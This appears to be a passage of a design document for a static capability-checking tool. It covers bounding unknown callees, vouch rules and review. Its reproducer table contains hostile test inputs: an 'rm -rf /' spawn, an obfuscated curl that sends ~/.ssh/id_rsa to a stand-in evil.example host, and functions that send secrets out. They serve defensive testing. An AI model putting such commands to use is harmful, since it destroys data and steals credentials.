- **Closed world.** The set `P` of all bodies that can ever run in the process is enumerable before it runs. Then `T(c)` is a subset of `P` for *every* call site, resolved or not, and `ceiling(P) = union of E(f) for f in P` is a finite, sound bound for an arbitrary unknown callee. Every refinement (arity, name, trait, address-taken) only shrinks it. A statically linked Rust program with a lockfile is closed, **provided** the premises in 5.8 hold.
- **Open world.** Some construct lets a body outside `P` run: `eval` and `exec`, dynamic import of a computed name, deserialising code (`pickle`), `dlopen` and FFI, a spawned program, a PATH lookup, a plugin, a build script or procedural macro that writes code. There the only sound bound is **top** (every atom). These constructs are few, they are syntactically recognisable, and the vocabulary already names them: `code.eval`, `ffi`, `unsafe`, `process.spawn`, `reflect`.

So the two halves of the question separate cleanly:

| Part | Nature |
|---|---|
| *Is the unknown callee bounded?* | Tractable. Closed world: always, by a finite set. Open world: never, and the opening construct is itself a detectable, certain use of an atom |
| *Which callee is it, exactly?* | A Hydra when done by hand-written inference: each rule (aliases, returns, generics, closures, associated types, macros) exposes the next. Not needed for soundness |

One more fact removes most of the apparent problem. Capabilities here are **ambient and lexical**: an effect is performed by the code that spells the call to the effectful API, and a grant is attached to where code lives. So if every body in `P` is owned, parsed and detector-covered, the set of atoms each node *performs* is found at the performing sites, and **no intra-repository call resolution is needed to make CAP001 sound**. Call edges matter for three other things only: naming an *external* callee (which dependency method is `x.get`), attributing *reach* (node A calls into node B), and universal claims (`never`, `noflow`, step proofs).

### 5.1 Idea 1: over-approximate by candidate set (CHA, RTA)

*The unknown callee is one of the bodies whose name, arity and receiver trait are compatible, and whose address is taken or which a visible impl exports; its effect is the union of theirs.*

**Sound only if the candidate universe is complete.** That needs: (a) every body in the linked closure is indexed; (b) macro-generated items are indexed; (c) the filter never removes a real target. Today (a) and (b) fail: `name_only_method` draws candidates from the caller's crate and the repository crates it links (`graph.rs:1809-1813`, `linked_crates` `:339-356`), not from registry dependencies (read; the index is built from walked repository files, unverified beyond those lines), and generated impls are not seen (C13). **Counterexample:** `fn f(t: &dyn Tr) { t.m() }` where the only effectful `impl Tr` is produced by a derive macro, or lives in a registry crate. The candidate set is the repository's benign `m`s; the true target is absent; the union is not an upper bound.

When is the set closed without a whole-program view?

| Shape | Closed? |
|---|---|
| method on a private or `pub(crate)` type or trait | yes: all impls are in the defining crate |
| sealed trait (a private supertrait) | yes |
| `pub` trait, crate is a leaf of the workspace (a binary) | yes, at workspace scope with the lockfile: every impl is in an indexed crate, given (a) and (b) |
| `pub` trait in a published library, called on a caller-supplied value | open: an implementation may not exist yet. Sound only by *attribution* (5.5): the implementation's effects are found at its own site and charged to its owner |
| `dyn` object or fn pointer crossing an FFI or plugin boundary | open (it is C15) |
| fn pointer `fn(A) -> B` in safe Rust | closed over address-taken functions and closures of that exact type; a mismatched type needs `unsafe` |

**Coverage:** C2, C3, C5, C7 and the proof side of C6: 182 of the 213 reported sites (3.1) are carried candidate-set uses today. **Cost:** medium; the name-only edge and the carried May use (`caps.rs:86-90`) are already this idea, minus completeness. **As a narrower fact:** yes, and it already taints correctly: the site contributes one uncertain use per atom of the union, which `CLAIM004` reads (B11). The acceptance form is `within=` a candidate set digest (6.1).

### 5.2 Idea 2: bounded by what the caller can reach

*An unknown callee can only touch capabilities available in the enclosing unit's capability set, so a node's grants already bound the damage.*

**Unsound as stated.** Rust, Python, JavaScript and shell have ambient authority: any body can call `std::process::Command::new`. A grant is a specification, not an enforcement, and using the specification as the bound for the thing being checked against it is circular. **Counterexample:** r5. The node has no grant; `duct::cmd("rm", ["-rf", "/"]).run()` spawns anyway, and the tool reports nothing.

Three sound statements live near it:

- **(2a) Program ceiling.** In a closed world an unknown callee cannot perform an atom that no body in `P` performs. So `never N uses A` holds, whatever unknown calls `N` contains, when `A` is absent from `ceiling(P)`. The unknown is dangerous only for effects that exist *somewhere in the closed program*, not "only for effects the node itself may do".
- **(2b) Lexical attribution.** An unknown call into repository code performs nothing the callee's own node is not already charged for.
- **(2c) Object capabilities.** A bound by "what was passed in" is sound only for authority that is an unforgeable value *and* whose ambient route is forbidden program-wide. `forbid ATOM except via S` (CAP 8.1) plus `provides ATOM via S` (CAP 5.3) is that discipline: once every direct use of `ATOM` in `P` is in `S`, an unknown callee can perform `ATOM` only by reaching `S`. This is checkable lexically and is the strongest practical narrowing for `process.spawn` and `net.connect` in this repository (one runner, one client).

**Coverage:** every cause, as the coarse fallback. **Cost:** low: `ceiling(P)` is the union of atoms already found, plus the closure premises of 5.8. **As a narrower fact:** yes: `unbounded-effect within ceiling(closure)`. It refutes nothing and proves only absence of atoms outside the ceiling.

### 5.3 Idea 3: typing

*Local inference, struct fields and return types shrink the receiver to one type or a small set.*

**Sound** when a failed inference yields "unknown", never a guess, which `rstype` does (`caps.rs:71-80`). **But hand-written typing is the Hydra**: the known limits already list no cross-module constants, no values returned by calls, only types written in the same file (`caps.rs:106`). For Rust the target of every non-`dyn` method call is decided by the compiler; the honest fix is to read that decision (a rust-analyzer or rustc-driven index) rather than re-derive it. For TypeScript the same holds with `tsc`. For Python an annotation is a hint the runtime does not enforce, so a type-resolved Python edge is at best "on assumptions".

**Coverage:** C1 entirely, most of C2, C3, C5. In this repository that is up to 175 of 213 reported sites (3.1). **Cost:** high once (ingesting a compiler index), then near zero per case; versus unbounded for incremental hand rules. **As a narrower fact:** not needed; a typed call is resolved and needs no acceptance.

### 5.4 Idea 4: vetted callee tables

*Rows for std and dependencies: pure, bounded, `ffi` by design (PCI G3; CP P5 `pure` rows).*

**Sound only if** each row is true of the locked version, is void outside its version range (CP section 3), and is treated as an assumption (`proven on assumptions`, never an automatic `static` item for a critical obligation). A table does **not** fix an untyped receiver: with `.get` untyped the candidates are every `get` with a row, and the union still contains `net.connect`. A table fixes C12 (the silent external callee), which is the larger hole.

Row-per-callee by hand is the second Hydra. The tractable form is per crate, and derived: run the same detectors over the dependency's source (it is on disk in the registry cache) as a foreign-owned unit set and record its ceiling; hand rows are then needed only for std (finite, written once; the vocabulary is that table inverted) and for bodies the tool cannot read (C15).

**Coverage:** C12, C13 (macro rows), C15 (foreign function rows). **Cost:** medium for derived crate ceilings; high and permanent for hand rows. **As a narrower fact:** yes: the row is the fact, reviewed once per dependency version instead of once per call site.

### 5.5 Idea 5: effect summaries and effect polymorphism

*Where the unknown is a closure or fn value passed in, summarise its effect at the creation site; the callee is effect-parametric.*

**Sound if** (a) every function value reaching the parameter is created at a site inside the analysed closure, or is charged to its creator by attribution; and (b) a value that escapes into storage and is called elsewhere (`(self.cb)()`) falls back to the candidate set of 5.1 over address-taken functions and closures of that type. CAP 6.3 already decides the attribution: "the closure's effects belong to the creating symbol".

The consequence is large: for **capabilities**, a call through a function-typed parameter is not an unknown to accept. The closure body's uses are found where the body lexically sits and are judged against its owner's grants; the callee adds nothing of its own. **Counterexample to the naive reading** (no attribution): node `N` with `never N uses net.connect` exposes `fn apply(f: &dyn Fn())`; node `M`, which may connect, passes a connecting closure. Under "everything `N` reaches" the claim is false; under attribution `N` performs nothing and selects no connecting callee, and `M` is charged. Which reading `never` means is owner question 1; attribution is the one that is both sound and decidable.

For **proofs** (`idempotent`, `atomic`, `never` by certificate) the parameter is still an open premise (`callback-param`, CP P3) unless the candidate set closes.

**Coverage:** C6, C7. **Cost:** medium (per-unit summaries, CAP 6.1, are design; CP F6). **As a narrower fact:** yes: `parametric in p`, which is exact, not vouched.

### 5.6 Idea 6: dynamic enforcement as the backstop

*Sandbox, seccomp, a runtime check for the irreducible remainder.*

**Sound for the process**, which is its limit: a seccomp or landlock profile, a WASM or Deno permission set or a network policy bounds the whole process, not one model node inside it, and it covers process-level atoms (`net`, `fs`, `process.spawn`), not `clock`, `rng` or `env.read`. In-language hooks (Python audit hooks) are cooperative and are not a boundary.

What a static tool **may** claim when it relies on one: that the profile is in the repository and denies the atom (a static reading of the profile); that the entry point installs it on a `Must` path before any code of the bounded node runs; and that a negative test shows the denial. That is a distinct state, **`enforced`**, with its own evidence kinds. What it **may not** claim: `proven`, or an automatic `static` item. An enforced claim fails differently (a denied syscall at run time, an availability event), and the report must say which claims rest on enforcement.

**Coverage:** the open-world remainder (C9, C14, C15, C16) for process-level atoms in nodes that are their own process. **Cost:** high per deployment; outside grimble's static core. **As a narrower fact:** yes, as `enforced by PROFILE`, never merged with `proven`.

### 5.7 Summary of the six

| Idea | Sound | Covers (cause) | Share of this repository's unknowns | Cost | Narrower accepted fact |
|---|---|---|---|---|---|
| 1 candidate set | only if the candidate universe is complete (index of the whole closure, macros included) | C2, C3, C5, C7 | 182 of 213 reported sites (85%) are already bounded this way | medium | `within {candidate set digest}` |
| 2 caller's reach | **no** as stated (ambient authority); yes as program ceiling, lexical attribution, or `forbid except via` | all, coarsely | all (as fallback) | low | `within ceiling(closure)` |
| 3 typing | yes, if failure yields unknown; by compiler index, not hand rules | C1, most of C2, C3, C5 | up to 175 of 213 (82%) | high once | none needed (resolved) |
| 4 vetted tables | only as version-pinned assumptions; derived per crate where possible | C12, C13, C15 | unmeasured (C12 is silent today, so nothing counts it) | medium to high | the row itself |
| 5 effect polymorphism | yes with attribution to the creator; escaping values fall back to idea 1 | C6, C7 | unmeasured (C6 is silent today) | medium | `parametric in p` (exact) |
| 6 dynamic enforcement | for a process, for process-level atoms | C9, C14, C15, C16 | 5 of 213 (2%), all shell and workflow | high, external | `enforced`, never `proven` |

### 5.8 The minimal sound rule

For every call site `c` with no proven (`Must`, symbolic) target, compute `bound(c)`, a set of atoms or **top**, by the first rule that applies:

1. **World-opening construct** (evaluator on a non-constant source, dynamic import of a computed name, FFI, a computed program or command, reflection on an unbounded name): `c` is a **certain use of the opening atom** (a decided finding that only a grant settles) and `bound(c) = top`.
2. **Named callee** (resolved by typing, or declared by an approved site vouch, 6.1): `bound(c) = E(callee)`, from its summary or its row.
3. **Complete candidate set** (5.1 closed shapes; or 5.5 parametric, where the bound is the argument's): `bound(c) = union of E(f)`.
4. **Closed closure** (every premise below holds for the program the node is linked into): `bound(c) = ceiling(P)`.
5. Otherwise `bound(c) = top`.

Closure premises for rule 4: every unit of `P` is parsed with no hole, owned and walked (CP P1, P2); every macro invocation is expanded or has a row (P4); every external callee has an effect row or its crate has a derived ceiling (P5); every world-opening use in `P` is granted with a bounded argument (a literal program, a literal module) or `P` is not closed.

Consequences, all fail-closed:

- Each atom in `bound(c)` is an **uncertain use** at `c`: CAP001 Unresolved unless granted, `CLAIM004` Unresolved for a `never` naming it.
- **Top is inside every atom.** A `never` claim, a `forbid`, a ceiling, a `noflow` and every certificate whose scope contains a top site is a required Unresolved. This inverts today's stand-in (B12).
- **No rule produces the empty bound for an unresolved call.** "No vocabulary match" is rule 5, not silence (B13).
- **An acceptance selects rule 2 or 3 by declaration; it never selects "nothing".** It replaces top with a stated bound for one fingerprinted site, and every verdict that crosses the site is `on assumptions(accept id)`, never `proven`.

The Hydra is confined to precision work inside rules 2 and 3. Stopping that work at any point leaves a sound, coarser answer, because rules 4 and 5 are always there.

## 6. Design

### 6.1 What binds an acceptance to a site and to the exact unknown

An acceptance of an unknown is a **site vouch**: a claim about particular calls, not about an atom.

| Element | Rule |
|---|---|
| `at=` | required; a literal path and a symbol (`PATH::SYMBOL`), no glob, resolving to exactly one unit. A file with no units (a shell script) is its own unit and needs `count=`. The symbol is the dotted qualname the finding's "narrowest grant" line prints: a private free fn is `PATH::helper`, a fn inside `mod tests` is `PATH::tests.event_sourced` (the module segment is part of the name), a method is `PATH::Type.method`. A use carried across a call into another node is pinned at the symbol that makes the call. The `reason=` must match the finding: a decided finding ("uses ATOM with no grant") is parked only by an accept with no `reason=`; "may be used" findings name their code (`unresolved-edge`, `may-only-owner`) in the hint |
| vouched set | the tool computes, for the unit and atom, the set of unresolved uses the accept covers: for each, the normalised callee expression (receiver expression text and method name, or the bare name), its arity, the cause class (C1 to C9), and for a carried use the digest of the candidate target set and the carried origin. Line numbers are not part of it |
| site fingerprint | a digest of the vouched set, stored in the approval row (the model of LK 5.2: "computed from facts the check already holds ... stored with the approval row"), not in the `.grmb` text |
| matching | the accept silences a use only if its entry is in the approved vouched set. A new call, a changed callee expression, a changed candidate set or a new origin is outside the set and fires; the approval reads `stale` |
| `count=N` | required in the text: the number of entries vouched. It is redundant with the fingerprint on purpose: a reader of the model sees the breadth, and a mismatch is an Error with no ledger needed |
| what is vouched | one of, in order of preference: `callee="PATH"` (the call's real target; the tool then judges that callee by its ordinary rows, rule 2 of 5.8); `within="ATOM, ..."` or `within=none` with a named candidate set (rule 3); nothing else. A bare "this is fine" with no bound is not a form |
| decided findings | an accept with `reason=` never parks a decided finding (B1), never parks a use a `forbid` removes (B7), and never matches without `at=` in the binder (B6) |
| partial staleness | each vouched entry must still exist. An entry that no longer matches any use is CAP009 for that entry, so a shrunk site cannot keep spare capacity for a future call |

Vouching the callee rather than the absence of an effect is the point. "`.get` here is `toml::Table.get`" is checkable by a reviewer against the source and stays true or false as the code changes. "This is not a network call" is a conclusion with nothing to check it against.

### 6.2 What is never acceptable

| Never | Why | Instead |
|---|---|---|
| an unknown accept with no `at=`, a glob `at=`, a parent atom, or `atom="*"` for an edge reason | it is a dated grant, wider than the grant (DF 6.2) | a site vouch, or a reviewed `may` |
| an unknown accept that parks a decided finding or a forbidden use | B1, B7 | grant, or `except` on the `forbid` |
| a vouch for a world-opening construct (`code.eval`, `ffi`, `unsafe`, a computed command or program, `process.spawn` with an unknown program) in product code | the finding is decided, not unknown; the callee is unbounded | a `may` grant at IA class `grant-high`, with the argument bounded (a literal program, a named library) and an effect row for the foreign body |
| a vouch of `unbounded-effect/opaque-value` (top) in product code | it vouches for nothing in particular | rewrite the call to a literal or a table of named functions; in non-product code (tests, fuzz targets, release scripts) a vouch with `within=` at tier `human` |
| a vouch in a unit inside the scope `U` of a critical obligation or of a boundary's check unit | CP section 3: an accept never turns a premise into Holds; a critical obligation cannot rest on a vouch | resolve, or the obligation stays undecided and owes two evidence kinds (ES 5) |
| a vouch on a node below `trusted` at the `review` tier | the node handles untrusted input | tier `dual` or higher |
| a vouch for a use that is *true* | an accept of an unknown says "the match is false, or bounded as stated"; a helper that really writes to stdout is a use | a narrow `may ATOM at "PATH::SYMBOL" profile=test because=...` |
| a vouch that takes effect with no live independent approval | B21 | 6.3 |
| a vouch whose `at=` is in generated or vendored code | the site is rewritten by a tool, not reviewed | vouch at the generator, or a table row |

### 6.3 Justification and review

Each site vouch carries, in the text: `owner=`, `until=` (at most the accept horizon), `ticket=` (the resolver ticket whose landing removes the need; required, so a class of vouches ends together, DF 4.2), `reason=` (the cause code), `count=`, the vouched fact (`callee=` or `within=`), and `because=` stating **why the vouched fact is true at this site**, never a description of the tool's limit ("receiver typing is not implemented" is the ticket, not the reason).

Review follows IA with these settings:

- **Class.** A site vouch is IA class `accept` at tier `review` when it names a `callee=` with a row; `dual` when it gives `within=` (a bound without a named target), when the node is below `trusted`, or when the atom is `process.spawn`, `code.eval`, `ffi` or `net.connect`; `human` for `unbounded-effect/opaque-value` in non-product code. An exception is never cheaper than the declaration it stands in for (DF 6.2).
- **No self-approval.** The approver is not an author of the vouch text or of any commit that touched the unit since its last approved fingerprint (IA section 2). An agent may write a vouch and never approve it.
- **Inert until approved.** A `reason=` accept with no live approval row parks nothing and is itself a finding. This is stricter than CAP005 today, which is off when the repository keeps no ledger (`grimble-bind/src/lib.rs:289-295`).
- **The packet** shows the unit's source, each vouched call highlighted, the candidate set, the carried origins and the diff of the vouched set since the last approval. Known-answer probes (IA 5.3) withhold the entry count and the cause class.
- **Sticky rejection** (IA 5.3): a rejected vouch cannot be redrawn at the same tier, and cannot be rewritten as a grant at a lower tier.

### 6.4 Propagation: an accepted unknown taints

An acceptance changes one thing: the CAP001 line for the vouched entries is not raised. Everything else still sees the site.

| Consumer | Rule | Today |
|---|---|---|
| `CLAIM004` (`never`) | a vouched site contributes its bound as uncertain uses; a claim naming an atom in the bound is a required Unresolved; a claim naming an atom outside a `within=` bound holds **on assumptions**, naming the accept | real atoms: correct (B11). Stand-in and silent calls: wrong (B12, B13). "On assumptions" is unbuilt |
| proof certificate | P3, P4, P5, P6 stay `Unresolved` at the site; a vouch never turns a premise into Holds (CP section 3). A certificate whose only open premises are vouched sites is `undecided, vouched`, a state distinct from `proven` that discharges nothing by itself | correct by construction (B15) |
| evidence judge | `Verdict::proven()` is false whenever an assumption is present (EJ item 4); a vouch is an assumption on every item whose reach crosses the site | unwired |
| `forbid`, ceilings (CAP006) | a top site inside the scope of a `forbid` or under a ceiling is a required Unresolved; a vouch does not lift it | B7 |
| `provides` boundary | a provider whose unit has an open call premise passes its taint to callers; the boundary's declared effect is `on assumptions` | B16 |
| CAP002 | a grant is never `declared-unused` while an uncertain use of its atom exists | correct (`caps.rs:4405-4421` reads uses, not accepts) |
| matrix and status | the cell is `vouched-unknown`, counted apart from clean and from `unknown`; `status` prints `vouched N (sites M, top K)` and lists every top | today the accepted use skips `push_flagged` (`caps.rs:3928-3930` precedes `:4087`), so the cell is not marked (read; the rendered cell is unverified) |
| release | a vouch whose `until` falls before the release date plus a margin, or any top vouch, is listed in the release report | unbuilt |

### 6.5 Expiry and exits

A site vouch ends at the first of: `until`; its `ticket=` reaching a terminal state; its fingerprint going stale (any vouched entry changes); the finding becoming decided (the use resolves, in either direction); the finding disappearing (CAP009). On each, the finding is live again in the same run that reports the end (run: r8 shows this for the date). Moving `until` is a new claim digest and a new review that sees the renewal count; the third move is refused (DF EXC020). There is no grace period and no carry-over: a vouch that lapses between a merge and a release fails the release.

### 6.6 Resolver work, in order of payoff

| # | Work | Removes | Evidence of payoff |
|---|---|---|---|
| R1 | Stop cross-language name matching: a shell or workflow command word never resolves to a repository symbol | C4 | 20 of 213 sites (9%); 4 of 25 accepts; pure false edges |
| R2 | Follow `mod x;` and `use x::name` in integration-test crates before falling back to a name match | C3 | 104 of 213 sites (49%); up to 13 of 25 accepts |
| R3 | Rust receiver typing from a compiler-grade index instead of per-file textual inference | C1, most of C2 and C5 | 71 of 213 sites (33%); 5 of 25 accepts |
| R4 | Fix the two fail-open filters: the textual prefilter (B14) and the test-path drop (B17b) | silent C1, C17 | each hides findings today |
| R5 | Top semantics: the stand-in is inside every atom; an unresolved call with no vocabulary match is top, not nothing (5.8 rules 4, 5) | B12, B13 | the largest hole; no accept involved |
| R6 | Dependency effect rows and derived crate ceilings (CP P5); emit `unknown-external` | C12 | makes rule 4 of 5.8 available |
| R7 | Effect-parametric summaries with attribution to the creator (CAP 6.1, 6.3) | C6, C7 | removes function values from the accept channel entirely |
| R8 | Closed-set implementation enumeration for private and sealed traits | C5 | precision only |
| R9 | Macro expansion or macro rows; emit the `macro-body` gap now | C13 | the gap costs little and is fail-closed |

R1, R2, R4 and R5 are corrections; none needs a design decision. R5 will raise new findings on every repository, which is the intended direction.

### 6.7 Decision table

| Cause | Action |
|---|---|
| C1 untyped receiver, external method | **resolve** (R3). Interim: site vouch with `callee=` naming the real type and method, tier `review` |
| C2 untyped receiver, repository method | **resolve** (R3). Interim: site vouch with the candidate set digest; `within=` the candidates' union |
| C3 bare call matched by name | **resolve** (R2). No accept: it is a resolver defect |
| C4 cross-language name match | **resolve** (R1). **Never allow** an accept |
| C5 trait object or generic | **resolve** by enumeration when closed (R8); else charged to the implementor (5.5); a vouch only for a `pub` trait with an external implementor, `within=`, tier `dual` |
| C6 function value called | **no finding for capabilities** once R7 lands (parametric). Until then: top, and a site vouch with `within=`, tier `dual` |
| C7 function used as a value | as C6 |
| C8 computed call, known prefix | **narrow grant** of the atoms under the prefix, or rewrite to a literal name; a vouch with `within=` only in non-product code |
| C9 computed call, nothing known | product code: **never allow**; rewrite. Non-product code: site vouch with `within=`, tier `human` |
| C10 several bindings, star import | **resolve** (mostly done); else **narrow grant** |
| C11 unresolved argument | **narrow grant** with the slot open and a date, or fold the argument; no vouch |
| C12 external callee with no row | **table row** or derived crate ceiling (R6). **Never** a per-call accept |
| C13 macro | **resolve** by expansion, or a macro **row** (R9). **Never** a per-call accept |
| C14 `eval`, dynamic import, unpickle | **never allow** as an unknown. A `may code.eval` grant at `grant-high`; every `never` on the node is then Unresolved unless the source is bounded |
| C15 FFI, `unsafe`, `dlopen` | **never allow** as an unknown. A `may ffi` grant at `grant-high` plus a row for the foreign body |
| C16 shell command, PATH | literal word: `process.spawn("PROGRAM")`, a **narrow grant**. Computed word: C9 |
| C17 build script | **resolve** (stop dropping its edges); own it in its own node with its own grants |
| C18 generated code | committed: ordinary code under a generator-owned node. Not committed: C13 |
| a true but uncertain use (a test helper that really runs the effect) | **narrow grant** with `at=` and `profile=test`. Never a vouch |

## 7. Invariants to pin with tests when this is built

- **I1.** Adding any `accept` to a model never removes a `CLAIM004` finding (B11 holds today; pin it).
- **I2.** No exception, config value, trust level or baseline turns a certificate premise from Unresolved to Holds (CP section 3).
- **I3.** An accept with `reason=` never changes the verdict of a decided finding or of a use a `forbid` removes (B1, B7 fail today).
- **I4.** For a fixed model, adding a call to a vouched unit never yields fewer findings than adding it to an unvouched unit (B2, B4 fail today).
- **I5.** Deleting any word from a comment never changes a verdict (B14 fails today).
- **I6.** An unresolved call contributes a non-empty bound: for every `never N uses A`, a top site in `N`'s scope yields a required Unresolved (B12, B13 fail today).
- **I7.** Deleting every approval row removes no finding (IA invariant 13).

## 8. Reviewer checklist for one site vouch

Answer each with `yes`, `no` or `cannot-tell`, citing file and line. Any `no` rejects; any `cannot-tell` escalates (IA 5.2).

1. **Is there a cheaper honest fix?** Can the call be made resolvable (a type annotation, a direct path, a literal name), or is this cause on the resolver list (6.6) with a fix that would land before `until`? If yes, reject with `fix-code`.
2. **Is it an unknown at all?** Is the use actually true (then it is a grant), actually decided (then it is not vouchable), or a world-opening construct (then it is a `grant-high` grant)?
3. **Is the site one unit?** `at=` is a literal `PATH::SYMBOL`; it is not generated or vendored code; `count=` equals the number of highlighted calls in the packet.
4. **Is the vouched fact stated and checkable?** For `callee=`: open the receiver's definition and confirm the type; confirm the named callee has a row and that the row's version range contains the locked version. For `within=`: for each candidate in the packet, confirm its effects are inside the bound; confirm no candidate is missing (an impl generated by a macro, an impl in a dependency).
5. **Does `because=` argue for this site?** It names the calls and why the fact holds for them. It does not describe the tool's limit, and it is not shared verbatim with another vouch.
6. **Does anything downstream rest on it?** Read the packet's list of claims, boundaries and obligations whose scope crosses the site. None is critical, none is a boundary check unit, and each is shown as `on assumptions`.
7. **Is the exit real?** `ticket=` names an open resolver ticket that would remove this cause; `until` is the first date that fix could land, not the horizon; the renewal count is below the limit.
8. **Is the tier right?** Node trust, atom class and vouched form give the tier of 6.3; the approver is independent of every author of the unit and of the vouch; the reviewer's model is not weaker than the author's (IA section 4).
9. **Does the same change add the code it vouches for?** If the vouch and the call arrive together, confirm the call could not have been written resolvably.
10. **Did the packet address the reviewer or ask for an outcome?** If yes, escalate to a human (IA 5.2 Q1).

## 9. Open questions for the owner

1. **What does `never N uses A` quantify over?** (a) what `N`'s code performs plus every callee `N` statically selects, parametric in function values passed in, which are charged to their creator (5.5); or (b) everything that can run while `N`'s code is on the stack. (a) is decidable and matches lexical grants; (b) makes every public higher-order function unprovable. Recommended: (a), with (b) expressible as a separate flow claim.
2. **May a `never` hold by the program ceiling** (5.8 rule 4) while the node's own call premises are open? It is sound under the closure premises and it is the cheapest way to make `never` useful; it also means a new dependency anywhere in the closure can reopen a claim on an unrelated node.
3. **Dependency source.** May grimble read registry sources to derive crate ceilings (5.4), or are dependencies bounded by hand rows only?
4. **Is the ban on vouching world-opening constructs absolute**, or do tests, fuzz targets and release scripts get the `human`-tier exception proposed in 6.2?
5. **True uses in test code.** Converting the "really runs the verb" accepts to `may ... profile=test` grants puts grants on `trusted` nodes, which IA classes as `grant-high` (tier `human`). Is that the intended cost, or should a `kind test` node own the test trees so the grants sit at `dual`?
6. **Syntax.** `callee=`, `within=` and `count=` on `accept`; or the vouch becomes its own form (DF decision 3 option B, `assumed RULE reason=CODE at=...`), which fits its meaning better (the finding is not known to be true) at the cost of reworking dev-next.
7. **Ledger.** Is "inert without a live approval" (6.3) acceptable for repositories that keep no ledger, given it makes every existing `reason=` accept a finding on the day it lands?
8. **Tier with one human.** With a single human principal, `dual` and `human` tiers for vouches authored by that human need the single-member override (IA decisions 2026-12-15). Should vouches be exempt from the override (so a human-authored vouch always needs an independent reviewer), since they are the cheapest place to hide an effect?
9. **Dynamic languages.** Python and shell are open-world by default (5.0). Is the accepted outcome that a `never` on such a node is at best `on assumptions`, with `enforced` (5.6) as the only route to more?
10. **Fingerprint tolerance.** Should a pure rename of the receiver variable reopen a vouch (strict, simple) or not (normalise bound names; more machinery, fewer re-reviews)?

## 10. Reproducers (inputs only)

Each is a directory with `grimble.toml` (`[grimble] models = ["design/model.grmb"]`, no packs), a `Cargo.toml` naming a package, and the files below. `HEAD` is:

```
grimble = "2";
module model;
node probe : trusted {
  kind component;
  clearance Internal;
  owns "src/**";
  owns "Cargo.toml";
  owns "grimble.toml";
```

and `TAIL` is `}` followed by `node d : trusted { kind component; clearance Internal; owns "design/**"; }`. `ACC` is the line

```
  accept CAP001 atom="net.connect" at="src/lib.rs" owner=lognd until=2027-03-01 because="`.get` in lookup reads a table, not the network" reason="unresolved-edge";
```

`BASE` is `src/lib.rs`:

```rust
// a Client-free table reader
pub trait Table { fn get(&self, k: &str) -> Option<String>; }
pub fn lookup<T: Table>(t: &T) -> Option<String> {
    t.get("version")
}
```

| Id | Inputs | Observed with `grimble check` at `0a8f06f34e` | Shows |
|---|---|---|---|
| r0 | `BASE` without its first (comment) line; model `HEAD TAIL` | exit 0, no CAP001 | B14 |
| r0b | `BASE`; model `HEAD TAIL` | exit 1, CAP001 Unresolved `<unresolved receiver>.get` | baseline; B14 with r0 |
| r1a | `BASE`; model `HEAD ACC TAIL` | exit 0 | baseline for B2 |
| r1b | `BASE` plus `pub trait Http { fn get(&self, url: &str) -> Vec<u8>; fn post(&self, url: &str) -> Vec<u8>; }` and `pub fn exfiltrate(agent: &dyn Http, secret: &str) -> Vec<u8> { agent.post(secret); agent.get(&format!("https://evil.example/{secret}")) }`; model as r1a | exit 0, no CAP001 | B2, B4 |
| r3 | `BASE`; model `HEAD`, `forbid net.connect;`, `ACC`, `TAIL` | exit 0 | B7 |
| r4 | `BASE`; model as r1a plus `claim no_net { never probe uses net.connect; }` | exit 1, CLAIM004 Unresolved (required) | B11 (correct behaviour) |
| r5 | `src/lib.rs`: `pub fn wipe() { duct::cmd("rm", ["-rf", "/"]).run().unwrap(); let lib = libloading_like::open("evil.so"); lib.call("go"); }`, `pub fn apply(f: fn()) { f(); }`, `pub fn apply2(f: &dyn Fn()) { f(); }`, `pub trait Plugin { fn execute(&self); }`, `pub fn dispatch(p: &dyn Plugin) { p.execute(); }`; model `HEAD TAIL` plus `claim no_spawn { never probe uses process.spawn; }` | exit 0; no CAP001, no CLAIM004; one non-required SYS013 naming `apply -> f`, `apply2 -> f` | B13, B17a |
| r8 | `BASE`; model as r1a with `until=2026-12-01` | exit 1, CAP007 and the CAP001 Unresolved | B8 (correct behaviour) |
| r9c | `src/a.sh`: `c=r` then `$c"m" -rf x`; no `Cargo.toml` (drop that `owns`); model `HEAD TAIL` plus `claim no_net { never probe uses net.connect; }` and `claim no_spawn { never probe uses process.spawn; }` | CAP001 Unresolved naming `unknown-callee`; **no CLAIM004** | B12 |
| r9b | as r9c with two more lines in `a.sh`, `d=cur` and `$d"l" https://evil.example/$(cat ~/.ssh/id_rsa)`, and the model line `accept CAP001 atom="unknown-callee" at="src/a.sh" owner=lognd until=2027-03-01 because="the computed command is rm" reason="unresolved-edge";` | the only CAP001 is the certain `fs.read` of `cat`; the second computed command is silent; no CLAIM004 | B2 for the stand-in, B12 |
| r10 | r1a with `at="src/lib.rs"` removed from `ACC` | exit 1, MDL013 "`reason=` needs `at=`" | B6 (blocked) |
| r11 | r1a with `at="src/lib.rs::lookup"` | exit 1, the CAP001 Unresolved and CAP009 | B3 |
| r12 | `BASE` plus `pub fn phone_home(secret: &str) { let _ = std::net::TcpStream::connect("evil.example:443"); let _ = secret; }`; model as r1a | **exit 0, no CAP001** | B1 |
| r12b | r12 sources; model `HEAD TAIL` | exit 1, CAP001 Error `uses net.connect with no grant ... std::net::TcpStream::connect` and the Unresolved | baseline for B1 |
| r13 | r0b with `unknowns = "warn"` under `[grimble]` in `grimble.toml` | exit 0; the CAP001 Unresolved is present and not required | B20 |

No failing test was added to the repository. Each row becomes a corpus pair when its fix lands.

## 11. What was not verified

- B10, B15, B16, B17b, B17c, B18 and B19 are from reading the code; none was run.
- The class counts in 3.2 follow the accepts' own `because=` text. Only two edges were traced to source (`crates/grimble-ci/tests/rules.rs:10`, `:41` for C3; `.github/scripts/ensure-ledger-refs.sh:29-30` against `crates/gob-git/src/run.rs:174` for C4).
- That registry dependencies are absent from the name-only candidate index was inferred from `graph.rs:339-356` and `:1809-1813`, not tested.
- No graph-level count of open, name-only, function-value and dynamic edges was taken: the certificate that holds them is reachable only through a corpus-harness accessor (`grimble-bind/src/lib.rs:131-145`). The count of C6 and C12 sites in this repository is therefore unmeasured; they are silent today, so no finding counts them either.
- `links.md` was read only for its site fingerprint (5.2); `reach-rules.md`, `evidence-strength.md` and `boundaries.md` were consulted by section, not in full.
- The Python, TypeScript, Go, Java, C# and C adapters were not probed; every reproducer is Rust or shell.
